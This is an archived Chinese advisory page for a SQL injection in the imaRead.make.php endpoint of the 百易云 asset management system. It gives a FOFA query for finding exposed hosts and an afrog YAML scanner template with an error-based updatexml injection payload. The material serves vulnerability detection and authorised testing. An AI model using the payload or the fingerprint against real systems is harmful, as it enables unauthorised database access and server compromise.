---
title: 'baiyiyun-imaread-make-sqli: 百易云资管系统-imaRead.make.php-SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 百易
product: 百易云资管系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/baiyiyun-imaread-make-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vxB4fpBzWTe-HVhyPlYTWMJRHfLZmVS1JpUFfHSffWBpavaOd_B5wWh1NKcwtkWhtQUJFLSCMUgzHvlsYXKZd38Wuex28M3NaUrNYyMG1x0GHzHqEdZRu8Re09br_jaZNnhL3Kov6_4
references:
- https://mrxn.net/jswz/baiyishequ-adminx-make-project_id-sqli.html
- https://cn-sec.com/archives/4227144.html
- https://www.ddpoc.com/DVB-2025-9075.html
- https://github.com/kk12-30/2025hvv
- https://www.wlaqsys.com/archives/12328
- https://www.wlaqsys.com/page/3
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_623.html
---

# baiyiyun-imaread-make-sqli: 百易云资管系统-imaRead.make.php-SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vxB4fpBzWTe-HVhyPlYTWMJRHfLZmVS1JpUFfHSffWBpavaOd_B5wWh1NKcwtkWhtQUJFLSCMUgzHvlsYXKZd38Wuex28M3NaUrNYyMG1x0GHzHqEdZRu8Re09br_jaZNnhL3Kov6_4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：百易云资管系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

百易云资产管理运营系统 imaRead.make.php 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。fofa: body="media/css/uniform.default.css" && body="资管云" || body="不要着急，点此" || title="资管云"

## PoC

```yaml
id: baiyiyun-imaread-make-sqli

info:
  name: 百易云资管系统-imaRead.make.php-SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    百易云资产管理运营系统 imaRead.make.php 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。
    fofa: body="media/css/uniform.default.css" && body="资管云" || body="不要着急，点此" || title="资管云"
  reference:
    - https://cn-sec.com/archives/4227144.html
  tags: baiyiyun,sqli
  created: 2025/08/15

rules:
  r0:
    request:
      method: POST
      path: /adminx/imaRead.make.php?act=remake
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        feeItem[]=1+AND+updatexml(1,concat(0x7e,md5(12345678)),1)
    expression: |
      response.status == 200 && response.body.bcontains(b"XPATH syntax error:") && response.body.bcontains(b'25d55ad283aa400af464c76d713c07a')

expression: r0()
```

独立文件：[`pocs/2025/2025_baiyiyun-imaread-make-sqli-百易云资管系统-imaread-make-php-sql注入漏洞.yaml`](../../pocs/2025/2025_baiyiyun-imaread-make-sqli-百易云资管系统-imaread-make-php-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/baiyiyun-imaread-make-sqli.yaml
- https://mrxn.net/jswz/baiyishequ-adminx-make-project_id-sqli.html
- https://cn-sec.com/archives/4227144.html
- https://www.ddpoc.com/DVB-2025-9075.html
- https://github.com/kk12-30/2025hvv
- https://www.wlaqsys.com/archives/12328
- https://www.wlaqsys.com/page/3
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/2_1_623.html
